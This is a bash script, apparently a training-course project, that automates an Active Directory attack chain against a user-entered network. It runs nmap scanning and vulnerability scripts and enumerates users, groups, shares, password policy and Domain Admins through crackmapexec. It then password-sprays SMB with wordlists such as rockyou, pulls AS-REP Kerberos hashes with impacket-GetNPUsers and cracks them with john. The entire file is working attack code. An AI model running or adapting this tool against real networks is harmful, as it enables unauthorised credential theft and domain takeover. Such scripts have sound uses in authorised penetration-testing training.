#!/bin/bash

#The script will first check if the user is root and has "admin privaledges"
root_check(){
    if [[ ! $(id -u) == "0" ]];
        then
            echo "The tool must run as root."
            exit 1
    fi
}

hello(){
    figlet "Welcome!"
}

#The script will create a report folder + timestamp of the start of the script
reporting(){
ts=$(date "+%H:%M")
ts2=$(date "+%I:%M %p")
mkdir -p ./reports_$ts 2> /dev/null
echo "The tool will save output logs and reports at: $(pwd)/reports_$ts"
echo "The tool has started at: $ts2" >> "./reports_$ts/report.txt"
}

#The script will ask the user to input a network IP address and make sure that its valid
valid_ip(){
    read -p "Please enter your target network IP address [ip/netmask-10.0.0.0/24]: " network_ip
    ip="$(echo $network_ip | cut -d "/" -f 1)"
    netmask="$(echo $network_ip | cut -d "/" -f 2)"

    if [[ ! $ip =~ ^([0-9]{1,3}\.){3}[0-9]{1,3}$ ]];
        then
            echo "your ip address is invalid"
            echo "Please try again"
            sleep 2
            valid_ip
            return
    fi

    if [[ ! $netmask -lt 32 ]];
        then
            echo "Your netmask is invalid"
            echo "Please try again"
            sleep 2
            valid_ip
            return
        else
            echo "Your target ip address to scan is: $ip in the network mask: $netmask" | tee -a "./reports_$ts/report.txt"
    fi
    read -p "Please approve the network address to scan [y/n/exit]" ua
    
    if [[ $ua == "y" ]];
        then
            :
    elif [[ $ua == "n" ]];
        then
            echo "Start again and input the correct network ip address and netmask"
            sleep 2
            valid_ip
            return
    elif [[ $ua == "exit" ]];
        then
            echo "The tool will exit now.."
            exit 1
    fi
}

#The tool will ask the user for the domain name + optional Active Directory credentials
domain_ad(){
read -p "Please enter your target domain name: " domain_name
if [[ -z $domain_name ]];
    then
        echo "Invalid input.."
        domain_ad
        return
    else
        echo "Your target domain name is: $domain_name"
fi

read -p "Please enter an AD username (press 'Enter' to skip): " ad_user
read -p "Please enter an AD password (press 'Enter' to skip): " ad_pass
if [[ -z $ad_user ]];
    then
        :
    else
        echo "Your domain username is: $ad_user"
fi

if [[ -z $ad_pass ]];
    then
        :
    else
        echo "Your domain password is: $ad_pass"
fi
echo "--------------------------------------------------"
}

#The tool will ask the user which operation level he would like
operation_level(){
read -p "=== Operation Levels ===

[1] Basic
  • Scanning:     Basic scan
  • Enumeration:  Identify services + find DC and DHCP server IPs
  • Exploitation: Run vulnerability script

[2] Intermediate
  • Scanning:     Scan all TCP ports
  • Enumeration:  List IPs running FTP, SSH, SMB, WinRM, LDAP, and RDP,
                  list shared folders, run 3 domain enumeration scripts
  • Exploitation: Run password spray against domain users

[3] Advanced
  • Scanning:     Scan all TCP and UDP ports
  • Enumeration:  List all users, groups, and shares, show password policy,
                  find disabled and non-expiring password accounts,
                  list Domain Admins members
  • Exploitation: Request and attempt to crack Kerberos tickets

[*] Please select an operation level [1=basic,2=intermediate,3=advanced]:" OL

case $OL in
    1|2|3)
        echo "The user has chose operation level: $OL" >> "./reports_$ts/report.txt"
        ;;
    *)
        echo "Invalid input. Please enter 1, 2, or 3"
        operation_level
        return
        ;;
esac
}

#The script will scan the network using the selected operation level
scanning(){
    case $OL in
        1)
            echo "The tool will start the basic scan on the target: $network_ip"
            nmap -Pn --exclude 192.168.202.128 --open $network_ip -oN "./reports_$ts/nmap_scan" &> /dev/null
            awk '/Nmap scan report for/ {ip=$5} /Host is up/ {print "\n[" ++i "] Host: " ip} /^[0-9]+\/tcp[[:space:]]+open/ {print "    - Port: " $1 " (" $3 ")"}' "./reports_$ts/nmap_scan" > "./reports_$ts/hosts.txt"
            echo "The targets with open ports:" >> "./reports_$ts/report.txt"
            cat "./reports_$ts/nmap_scan" | grep -i "Nmap scan report for" | awk '{print $5}' >> "./reports_$ts/report.txt"
        ;;
        2) 
            echo "The tool will start the intermediate scan on the target: $network_ip"
            nmap -Pn -p- --exclude 192.168.202.128 --open $network_ip -oN "./reports_$ts/nmap_scan" &> /dev/null
            #nmap -Pn --exclude 192.168.202.128 --open $network_ip -oN "./reports_$ts/nmap_scan" &> /dev/null
            awk '/Nmap scan report for/ {ip=$5} /Host is up/ {print "\n[" ++i "] Host: " ip} /^[0-9]+\/tcp[[:space:]]+open/ {print "    - Port: " $1 " (" $3 ")"}' "./reports_$ts/nmap_scan" > "./reports_$ts/hosts.txt"
            echo "The targets with open ports:" >> "./reports_$ts/report.txt"
            cat "./reports_$ts/nmap_scan" | grep -i "Nmap scan report for" | awk '{print $5}' >> "./reports_$ts/report.txt"
        ;;
        3)
            echo "The tool will start the advanced scan on the target: $network_ip"
            nmap -Pn -p- -sS -sU --exclude 192.168.202.128 --open $network_ip -oN "./reports_$ts/nmap_scan" &> /dev/null
            #nmap -Pn --exclude 192.168.202.128 --open $network_ip -oN "./reports_$ts/nmap_scan" &> /dev/null
            awk '/Nmap scan report for/ {ip=$5} /Host is up/ {print "\n[" ++i "] Host: " ip} /^[0-9]+\/tcp[[:space:]]+open/ {print "    - Port: " $1 " (" $3 ")"}' "./reports_$ts/nmap_scan" > "./reports_$ts/hosts.txt"
            echo "The online hosts in the network:" >> "./reports_$ts/report.txt"
            cat "./reports_$ts/nmap_scan" | grep -i "Nmap scan report for" | awk '{print $5}' >> "./reports_$ts/report.txt"
        ;;
    esac
}

#The script will ask the user to select the target host for further script actions
host_selection(){
    echo "The tool has found the following hosts:"
    cat "./reports_$ts/hosts.txt" | grep Host
    echo "--------------------------------------------------"
    read -p "Please select your target host by number:" host_select
    target_ip=$(awk -v num="[$host_select]" '$1 == num {print $3}' "./reports_$ts/hosts.txt")
    if [[ -n "$target_ip" ]];
    then
        echo "You have selected the host: $target_ip" | tee -a "./reports_$ts/report.txt"
    else
        echo "Your input is invalid, please try again..."
        sleep 2
        host_selection
        return
    fi
}

#The script will enumerate the target based on the selected operation level
enumeration(){
    case $OL in
    1)
        echo -e "\nEnumeration basic stage starting now..."
        nmap -Pn -sV $target_ip -oN ./reports_$ts/basic_service_enum &>/dev/null
        echo "--------------------------------------------------"
        echo "The services found on the host are:" | tee -a "./reports_$ts/report.txt"
        awk 'BEGIN {print ""} /^[0-9]+\/tcp[[:space:]]+open/ {print "Port:", $1, $3}' ./reports_$ts/basic_service_enum | tee -a "./reports_$ts/hosts.txt"

        nmap -Pn -p 88,389 $network_ip --open -oG ./reports_$ts/target_dc.grep &>/dev/null
        dc_ip=$(cat ./reports_$ts/target_dc.grep | grep -E "389/open|88/open" | awk '{print $2}')
        echo "--------------------------------------------------"
        echo "The domain controller IP address is: $dc_ip" | tee -a "./reports_$ts/report.txt"

        nmap --script broadcast-dhcp-discover -oN ./reports_$ts/dhcp_discover &>/dev/null
        dhcp_server_ip=$(cat ./reports_$ts/dhcp_discover | grep Identifier | awk '{print $4}' | grep -v "192.168.202.254")
        echo "The DHCP server IP address is: $dhcp_server_ip" | tee -a "./reports_$ts/report.txt"
    ;;
    2)
        #The script will search for services and shared folders and will use nmap-NSE scripts for domain ENV
        echo -e "\nEnumeration intermediate stage starting now..."
        nmap -p 21,22,139,445,5985,5986,3389,389,636 --open $network_ip -oN ./reports_$ts/hosts_with_services &>/dev/null
        echo "--------------------------------------------------"
        echo "IP addresses that run FTP,SSH,SMB,WinRM,LDAP and RDP:" | tee -a "./reports_$ts/hosts.txt"
        awk '/Nmap scan report for/ {ip=$5} /Host is up/ {print "\n[" ++i "] Host: " ip} /^[0-9]+\/tcp[[:space:]]+open/ {print "    - Port: " $1 " (" $3 ")"}' ./reports_$ts/hosts_with_services | tee -a "./reports_$ts/hosts.txt"

        nmap -p 445 $target_ip --script=smb-enum-shares -oN ./reports_$ts/shares_enum &>/dev/null
        echo "--------------------------------------------------"
        echo -e "The tool has found the following shared folders:\n" | tee -a "./reports_$ts/report.txt"
        cat ./reports_$ts/shares_enum | grep '\\' | tee -a "./reports_$ts/report.txt"

        nmap -Pn $target_ip --script=smb-os-discovery,ldap-rootdse,smb-vuln-ms17-010 -oN ./reports_$ts/scripts_results &>/dev/null
        echo "--------------------------------------------------"
        echo -e "Extra data was found using some NSE scripts:\n" | tee -a "./reports_$ts/report.txt"
        grep -E '(defaultNamingContext|dnsHostName|ldapServiceName|^\| +OS:|Computer name|Domain name|State: VULNERABLE|CVE-|Risk factor:)' ./reports_$ts/scripts_results | tee -a "./reports_$ts/report.txt"
    ;;
    3)
        #The script will enumerate the server by executing crackmapexec flags and powershell commands
        if [[ -n $ad_user && -n $ad_pass ]];
            then
                echo -e "\nEnumeration advanced stage starting now..."
                for i in users groups shares pass-pol
                do
                    crackmapexec smb "$target_ip" -u "$ad_user" -p "$ad_pass" --"$i" >> ./reports_$ts/enum_users_groups_pass-policy
                done

                awk 'index($0, "badpwdcount:") {sub(/^.*\\/, "", $5); print $5}' ./reports_$ts/enum_users_groups_pass-policy | column > ./reports_$ts/domain_users
                echo "--------------------------------------------------"
                echo -e "[+] Domain Users found:\n"
                cat ./reports_$ts/domain_users

                sleep 1
                awk 'index($0, "membercount:") {sub(/[[:space:]]*membercount:[[:space:]]*[0-9]+.*$/, ""); sub(/^.*WIN-A8PBA9GL4GE[[:space:]]+/, ""); print}' ./reports_$ts/enum_users_groups_pass-policy | column > ./reports_$ts/domain_groups
                echo "--------------------------------------------------"
                echo -e "[+] Domain Groups found:\n"
                cat ./reports_$ts/domain_groups

                sleep 1
                echo "--------------------------------------------------"
                echo -e "[+] Shared folders found:\n" | tee -a "./reports_$ts/report.txt"
                grep -E 'READ|WRITE|Remote IPC' ./reports_$ts/enum_users_groups_pass-policy | awk '{print $5}' | tee -a "./reports_$ts/report.txt"

                sleep 1 
                echo "--------------------------------------------------"
                echo -e "[+] Password Policy found:\n" | tee -a "./reports_$ts/report.txt"
                awk '/Dumping password info/{p=1;next} p{sub(/.*WIN-A8PBA9GL4GE +/,""); if($0!="") print}' ./reports_$ts/enum_users_groups_pass-policy | tee -a "./reports_$ts/report.txt"

                crackmapexec smb $target_ip -u "$ad_user" -p "$ad_pass" -X 'Get-ADUser -Filter * | ?{$_.enabled -like "false"} | select -Property name' > ./reports_$ts/disabled_users 2>/dev/null
                d_users=$(awk '{print $(NF)}' ./reports_$ts/disabled_users | grep -vE 'command|SMBv1|Pwn|----|name' | awk 'NF {c++; s = (s ? s ", " : "") $0} END {printf "[+] Disabled Users found (%d):\n\n%s\n", c, s}')
                echo "--------------------------------------------------"
                echo "$d_users" | tee -a "./reports_$ts/report.txt"

                crackmapexec smb $target_ip -u "$ad_user" -p "$ad_pass" -X 'Get-ADUser -Filter * -Properties PasswordNeverExpires | ?{$_.PasswordNeverExpires -eq "True"}| select -Property name' > ./reports_$ts/passneverexpires_users 2>/dev/null
                pne_users=$(awk '{print $(NF)}' ./reports_$ts/passneverexpires_users | grep -vE 'command|SMBv1|Pwn|----|name' | awk 'NF {c++; g = g sprintf("%-18s", $0); if (c % 5 == 0) g = g "\n"} END {sub(/\n$/, "", g); printf "[+] Password Never Expires Users found (%d):\n\n%s\n", c + 0, (c ? g : "None")}')
                echo "--------------------------------------------------"
                echo "$pne_users" | tee -a "./reports_$ts/report.txt"

                crackmapexec smb $target_ip -u "$ad_user" -p "$ad_pass" -X 'Get-ADGroupMember -Identity "Domain Admins"  | select -Property name' > ./reports_$ts/admin_users 2>/dev/null
                a_users=$(awk '{print $(NF)}' ./reports_$ts/admin_users | grep -vE 'command|SMBv1|Pwn|----|name' | awk 'NF {c++; s = (s ? s ", " : "") $0} END {printf "[+] Domain Admins found (%d):\n\n%s\n", c, s}')
                echo "--------------------------------------------------"
                echo "$a_users" | tee -a "./reports_$ts/report.txt"
            else
                echo "The user most provide a username and password before using the advanced mode."
        fi
    ;;
    esac
}

#The script will exploit the target based on the selected operation level
exploitation(){
    case $OL in
    1)
        #For this stage it will look for vulnerabilities (CVEs)
        echo -e "\nExploitation basic stage starting now..."
        nmap -Pn $target_ip --script=vuln -oN ./reports_$ts/vuln_scan &>/dev/null
        echo "--------------------------------------------------"
        echo -e "The tool has found the following vulnerabilities:\n" | tee -a "./reports_$ts/report.txt"
        grep -A 999999 "Host script results:" ./reports_$ts/vuln_scan | tee -a "./reports_$ts/report.txt"
    ;;
    2)
        #For this stage it will attempt to brute force the server users using credentials lists
        #For the creativity part I have made a feature that the user can add custom usernames/passwords to the built-in creds list
        echo -e "\nExploitation intermediate stage starting now..."
        echo "--------------------------------------------------"
        echo "--- Current Users List ---"
        cat nuser_list
        echo "--------------------------------------------------"
        read -p "The tool will use the list above, would you like to add additional users to the list? [y/n]:" ua2
        if [[ $ua2 == "y" ]];
            then
                read -p "Please enter usernames (separated by spaces):" -a custom_users
                for u in "${custom_users[@]}"; do
                    echo $u >> nuser_list
                done
                echo "--------------------------------------------------"
                echo "--- Updated Users List ---"
                cat nuser_list
                echo "--------------------------------------------------"
        elif [[ $ua2 == "n" ]];
            then
                :
        elif [[ -z $ua2 ]];
            then
                :
        fi

        read -p "Would you like to use the tool's custom password list for brute force? [y/n]" ua3
        if [[ $ua3 == "y" ]];
            then
                echo "--- Current Passwords List ---"
                cat npass_list
                echo "--------------------------------------------------"
                read -p "The tool will use the list above, would you like to add additional passwords to the list? [y/n]:" ua4
                if [[ $ua4 == "y" ]];
                    then
                        read -p "Please enter passwords (separated by spaces):" -a custom_passwords
                        for p in "${custom_passwords[@]}"; do
                            echo $p >> npass_list
                        done
                        echo "--------------------------------------------------"
                        echo "--- Updated Passwords List ---"
                        cat npass_list
                        echo "--------------------------------------------------"
                elif [[ $ua4 == "n" ]];
                    then
                        :
                elif [[ -z $ua4 ]];
                    then
                        :
                fi
        elif [[ $ua3 == "n" ]];
            then
                npass_list="/usr/share/wordlists/rockyou.txt"
                echo "The tool will use 'rockyou.txt' for brute force..." | tee -a "./reports_$ts/report.txt"
        elif [[ -z $ua4 ]];
            then
                npass_list="/usr/share/wordlists/rockyou.txt"
                echo "The tool will use 'rockyou.txt' for brute force..." | tee -a "./reports_$ts/report.txt"
        fi

        crackmapexec smb $target_ip -u nuser_list -p npass_list --continue-on-success > ./reports_$ts/brute_force 2>/dev/null
        creds=$(awk '/Pwn3d!/ {print $5, $6}' ./reports_$ts/brute_force)

        if [[ -n $creds ]];
            then
                echo "--------------------------------------------------"
                echo "[+] Domain credentials found!" | tee -a "./reports_$ts/report.txt"
                echo "$creds" | tee -a "./reports_$ts/report.txt"
        else
            echo "--------------------------------------------------"
            echo "[-] Sadly, Domain credentials were not found."
        fi
    ;;
    3)
        #For this step it will request kerberos tickets by AS-REP roasting and will try brute force the extracted hashes
        if [[ -n $ad_user && -n $ad_pass ]];
            then
                echo -e "\nExploitation advanced stage starting now..."
                crackmapexec smb $target_ip -u $ad_user -p $ad_pass --users > ./reports_$ts/enum_domain_users
                cat ./reports_$ts/enum_domain_users | cut -d '\' -f 2 | awk '{print $1}' | grep -v 'SMB\|':'' > ./reports_$ts/users.lst
                impacket-GetNPUsers $domain_name/ -usersfile ./reports_$ts/users.lst -dc-ip $target_ip -request > ./reports_$ts/kerberos_bf
                grep '^\$krb5asrep\$' ./reports_$ts/kerberos_bf > ./reports_$ts/kerberos_hash
                echo "--------------------------------------------------"
                echo -e "[+] Hashes extracted successfully!\n"
                
                read -p "Would you like to use the tool's custom password list for brute force? [y/n]" ua5
                if [[ $ua5 == "y" ]];
                    then
                        john_wl="./npass_list"
                elif [[ $ua5 == "n" ]];
                    then
                        john_wl="/usr/share/wordlists/rockyou.txt"
                elif [[ -z $ua5 ]];
                    then
                        john_wl="./npass_list"
                fi
                echo "Brute forcing your target, Please wait..."
                john --format=krb5asrep --wordlist=$john_wl ./reports_$ts/kerberos_hash &> /dev/null
                john_output=$(john --format=krb5asrep --show ./reports_$ts/kerberos_hash | grep -v "password hashes cracked" | grep -v "^$" | cut -d '$' -f 4)
                if [[ -n $john_output ]];
                    then
                        echo "--------------------------------------------------"
                        echo -e "[+] Brute force Credentials found!\n" | tee -a "./reports_$ts/report.txt"
                        echo "$john_output" | tee -a "./reports_$ts/report.txt"
                    else
                        echo "--------------------------------------------------"
                        echo "[-] Sadly, Brute force credentials were not found." | tee -a "./reports_$ts/report.txt"
                fi
        else
            echo "The user most provide a username and password before using the advanced mode."
            exit 1
        fi
    ;;
    esac
}

#For the creativity part I have also made a summary of key findings in the script
key_findings(){
    echo "=================================================="
    echo "                  KEY FINDINGS"
    echo "=================================================="
    echo "Target Network     : ${network_ip:-N/A}"
    echo "Domain Name        : ${domain_name:-N/A}"
    echo "Operation Level    : ${OL:-N/A}"
    echo "Selected Host      : ${target_ip:-N/A}"
    echo "Spray Credentials  : ${creds:-Not detected}"
    echo "Cracked Kerberos   : ${john_output:-Not detected}"
    echo "--------------------------------------------------"
}

#The script will convert all files to text and then to one PDF file
pdf_save(){
    echo "Saving all results to pdf..."
    ( find "./reports_$ts" -type f ! -name 'results.pdf' -print0 | sort -z | xargs -0 enscript -B -f Courier9 -o - | ps2pdf - "./reports_$ts/results.pdf" ) &> /dev/null
    echo "DONE :D"
}

root_check
hello
reporting
valid_ip
domain_ad
operation_level
scanning
host_selection
enumeration
exploitation
key_findings
pdf_save